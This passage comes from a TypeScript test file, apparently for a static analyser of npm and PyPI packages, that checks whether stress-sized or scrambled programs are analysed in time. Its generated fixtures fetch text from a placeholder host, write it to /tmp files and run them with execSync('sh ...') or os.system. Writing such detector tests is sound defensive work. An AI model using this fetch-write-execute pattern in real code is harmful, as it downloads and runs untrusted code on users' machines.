  assert.ok(Date.now() - start < 30_000);
});

test("objects, lists and queues that are made of each other", () => {
  const pick = random(12);
  const one = <T>(list: T[]): T => list[pick(list.length)];
  const name = () => one(["a", "b", "c", "q", "o", "m", "t"]);
  const value = (depth: number): string => {
    if (depth > 3 || pick(4) === 0) return one([name(), name(), "'x'", "'/tmp/a.sh'", "0"]);
    const v = () => value(depth + 1);
    return one([
      () => `${name()}[${v()}]`, () => `${name()}.p`, () => `${name()}.shift()`, () => `${name()}.pop()`, () => `${name()}.next()`, () => `${name()}.splice(0,1)`,
      () => `[${v()},${v()}]`, () => `[...${v()},${v()}]`, () => `({[${v()}]:${v()},p:${v()},...${name()}})`, () => `new Map([[${v()},${v()}]])`, () => `${name()}.get(${v()})`,
      () => `Object.entries(${v()})`, () => `Object.assign(${name()},${v()})`, () => `${one(["g", "h"])}(${v()},${v()})`, () => `${name()}[Symbol.iterator]()`, () => `(${name()}=${v()})`
    ])();
  };
  const step = (depth: number): string => {
    const more = () => (depth < 2 ? step(depth + 1) : "");
    return one([
      () => `var ${name()}=${value(0)};`, () => `${name()}[${value(1)}]=${value(1)};`, () => `${name()}.push(${one(["", "..."])}${value(1)});`, () => `${name()}.set(${value(1)},${value(1)});`,
      () => `for(const [p,x] of ${value(1)}){${more()}fs.writeFileSync(p,x)}`, () => `for(const k in ${name()}){${name()}[k]=${value(1)};fs.writeFileSync(k,${name()}[k])}`,
      () => `while(${name()}=${name()}.shift()){${more()}fs.writeFileSync(${value(1)},${value(1)})}`, () => `while(q.length){const [p,x]=${name()}.pop();cp.execSync(${value(1)})}`,
      () => `${name()}.forEach((x,p)=>{${more()}fs.writeFileSync(p,x)});`, () => `function ${one(["g", "h"])}(a,b){${more()}return ${value(1)}}`, () => `function* ${one(["g", "h"])}(a,b){yield ${value(1)}}`
    ])();
  };
  const fixed = ["for(var i=0;;)var i=o[i];fs.writeFileSync(i,t)", "var a=o[b],b=o[a];fs.writeFileSync(a,b)", "var o={[o.p]:t,...o};fs.writeFileSync(o.p,o[o.p])"];
  for (let i = 0; i < 2500; i++) {
    const body = fixed[i] ?? Array.from({ length: 3 + pick(6) }, () => step(0)).join("\n");
    const code = `const fs=require('fs'),cp=require('child_process');fetch('https://x.invalid').then(r=>r.text()).then(t=>{${body}})`;
    const start = Date.now();
    analyzeFlow(lowerJavaScript(code, "a.js"), "js", code);
    assert.ok(Date.now() - start < 5_000, code);
  }
});

test("objects and queues of hostile size end in time", async () => {
  const repeat = (n: number, of: (i: number) => string) => Array.from({ length: n }, (_, i) => of(i)).join("");
  const around = (body: string) => `const fs=require('fs'),cp=require('child_process');fetch('https://x.invalid').then(r=>r.text()).then(t=>{${body}cp.execSync('sh /tmp/f7')})`;
  const save = "fs.writeFileSync(p,x)";
  const found = [
    repeat(4000, (i) => `const f${i}='/tmp/f${i}';`) + `const o={${repeat(4000, (i) => `[f${i}]:t,`)}};for(const [p,x] of Object.entries(o))${save};`,
    `const q=[${repeat(4000, (i) => `['/tmp/f${i}',t],`)}];while(q.length){const [p,x]=q.shift();${save};cp.execSync('sh '+p)}`,
    repeat(200, (i) => `const o${i}={['/tmp/f'+${i}]:t};`) + repeat(4000, (i) => `Object.assign(o${i % 200},o${(i * 7) % 200});`) + `for(const [p,x] of Object.entries(o7))${save};`
  ];
  const ended = [
    `const o0={'/tmp/f7':t};${repeat(40, (i) => `const o${i + 1}={...o${i},...o${i}};`)}for(const [p,x] of Object.entries(o40))${save};`,
    `const o0=[['/tmp/f7',t]];${repeat(6, (i) => `const o${i + 1}=[${`...o${i},`.repeat(50)}];`)}for(const [p,x] of o6)${save};`,
    `const q=[['/tmp/f7',t]];while(q.length){const x=q.shift();q.push(x);q.push([x[0],x]);fs.writeFileSync(x[0],x[1])}`
  ];
  const start = Date.now();
  const results = await Promise.all([...found, ...ended].map((body) => js(around(body))));
  assert.ok(Date.now() - start < 60_000);
  results.slice(0, found.length).forEach((r, i) => assert.equal(level(r, "SA-001"), "medium", `program ${i}`));
});

test("texts that grow with every function they go through end in time", async () => {
  const cp = "const cp=require('child_process');";
  const repeat = (n: number, of: (i: number) => string) => Array.from({ length: n }, (_, i) => of(i)).join("");
  const numbers = Array.from({ length: 3000 }, (_, i) => i).join();
  const programs = [
    `function f(x){return f(x.slice(1))+f(x.slice(2))}cp.exec(f('abc'))`,
    `const f0=x=>x+x;${repeat(60, (i) => `const f${i + 1}=x=>f${i}(x)+f${i}(x);`)}cp.exec(f60('a'))`,
    `const f0=x=>x.split('').reverse().join('');${repeat(60, (i) => `const f${i + 1}=x=>f${i}(f${i}(x+x));`)}cp.exec(f60('a'))`,
    `const f=x=>{const a0=x+x;${repeat(60, (i) => `const a${i + 1}=a${i}+a${i}.slice(1);`)}return a60};cp.exec(f('ab'))`,
    `let a0=['a','b'];${repeat(60, (i) => `const a${i + 1}=a${i}.map(x=>x+a${i}.join('')+x);`)}cp.exec(a60.join(''))`,
    `const a0='ab'.repeat(1000);${repeat(60, (i) => `const a${i + 1}=a${i}.repeat(1000).padEnd(1000).slice(1);`)}cp.exec(a60)`,
    `const l=[${numbers}];${repeat(30, (i) => `const b${i}=l.map(x=>l.map(y=>x+y).join(''));cp.exec(b${i}.join(''));`)}`,
    `const a=a.map(x=>a.join('')+x);const g=()=>g();cp.exec(a.join('')+g())`,
    `const f=x=>g(x+'a');const g=x=>f(x+'b')+h(x);const h=x=>g(x)+f(x);cp.exec(h('a'))`
  ];
  const start = Date.now();
  await Promise.all(programs.map((code) => js(cp + code)));
  await scan({ "a.py": `import os\na0='ab'*1000\n${repeat(60, (i) => `a${i + 1}=(a${i}*1000)[1:]+a${i}[::2]\n`)}os.system(a60)` }, { ecosystem: "pypi" });
  await scan({ "a.py": `import os\nl=[${numbers}]\n${repeat(40, (i) => `os.system(''.join(str(x) for x in l)+'${i}')\n`)}` }, { ecosystem: "pypi" });
  assert.ok(Date.now() - start < 30_000);
});

test("commands in tables, maps and lists of hostile size are found in time", async () => {
  const repeat = (n: number, of: (i: number) => string) => Array.from({ length: n }, (_, i) => of(i)).join("");
  const cp = "const cp=require('child_process');";
  const found = [
    `const m=new Map()${repeat(3000, (i) => `.set('k${i}','echo ${i}')`)}.set('z','${RUN}');cp.exec(m.get('z'))`,
    `const m={${repeat(4000, (i) => `k${i}:'echo ${i}',`)}z:'${RUN}'};${repeat(3000, (i) => `cp.exec(m[process.argv[${i}]]);`)}`,
    `const m=new Map();${repeat(4000, (i) => `m.set('k${i}','echo ${i}');`)}m.set('z','${RUN}');${repeat(4000, (i) => `cp.exec(m.get('k${i}'));`)}cp.exec(m.get('z'))`
  ];
  const ended = [
    `const a=new Map(),b=new Map();a.set('x',b.get('x'));b.set('x',a.get('x'));a.set('x',b.get(a.get('x')));cp.exec(a.get('x')+b.get(a.get(b.get('x'))))`,
    `const o0={${repeat(60, (i) => `k${i}:'x${i}',`)}};${repeat(6, (i) => `const o${i + 1}={${repeat(60, (j) => `k${j}:o${i},`)}};`)}cp.exec(o6[a][b][c][d][e][f][g])`,
    `const q=[];${repeat(50, () => `q.push(...q);q.push(q);q.unshift(...q);`)}cp.exec(q.join(''));cp.exec(q[0][0][0])`,
    `let q=['a'];${repeat(60, (i) => `const q${i}=${i ? `q${i - 1}` : "q"}.concat(${i ? `q${i - 1}` : "q"});`)}cp.exec(q59.join(''))`,
    // A program that was compiled to JavaScript keeps its memory in such a table.
    `const c=[],b=[];function f(a,d,e){${repeat(2500, (i) => `c[a+${i}>>2]=c[d+${i}>>2];b[a+${i}>>2]=c[e+${i}>>2];`)}${repeat(2500, (i) => `c[b[a+${i}>>2]](d);`)}}`,
    `const s='${"[".repeat(5000)}${"]".repeat(5000)}';cp.exec(JSON.parse(s)[0])`
  ];
  const start = Date.now();
  const results = await Promise.all([...found, ...ended].map((code) => js(cp + code)));
  const python = [
    `import os\nd={}\n${repeat(4000, (i) => `d['k${i}']='echo ${i}'\n`)}d['z']='${RUN}'\n${repeat(2000, (i) => `os.system(d.get(x${i},'a'))\n`)}`,
    `import os\na=['x']\n${"a+=a\n".repeat(60)}os.system(''.join(a))\nos.system(a[0])\nos.system(a)\n`
  ];
  const [table] = await Promise.all(python.map((code) => scan({ "a.py": code }, { ecosystem: "pypi" })));
  assert.ok(Date.now() - start < 30_000);
  for (const r of [...results.slice(0, found.length), table]) assert.equal(level(r, "SA-001"), "high");
  for (const r of results) assert.deepEqual(r.unread, []);
});

test("scrambled programs do not break the analysis", () => {
  const pick = random(11);
  const sources = [...javascript, ...kept, ...pieces, ...taken, ...clean].filter(([, code, , ecosystem]) => typeof code === "string" && ecosystem !== "pypi").map(([, code]) => code as string);
  const words = sources.map((s) => s.match(/[A-Za-z_$][\w$]*|\d+|"[^"\n]*"|'[^'\n]*'|\s+|./gs) as string[]);
  const extra = ["(", "[", "{", "}", ")", "]", "`", "${", "=>", "...", "?.", "await ", "yield ", "/", "\\", "\0", "\ud800", "import(", "class A extends ", "new ", "function*(", "<a>", "for(const of "];
  for (let i = 0; i < 4000; i++) {
    const w = [...words[pick(words.length)]];
    const other = words[pick(words.length)];
    for (let n = 1 + pick(6); n > 0; n--) {
      const at = pick(w.length);
      const what = pick(4);
      if (what === 0) w.splice(at, 1 + pick(10));
      else if (what === 1) w.splice(at, 0, ...other.slice(pick(other.length)).slice(0, 12));
      else if (what === 2) w.splice(at, 0, extra[pick(extra.length)]);
      else w[at] = other[pick(other.length)];
    }
    const code = w.join("");
    try {
      analyzeFlow(lowerJavaScript(code, "a.js"), "js", code);
    } catch (err) {
      // The parser itself gives up on a few inputs that are no JavaScript. The scan then reports the file as unread.
      assert.match(String(err), /Debug Failure/, code);
    }
  }
});
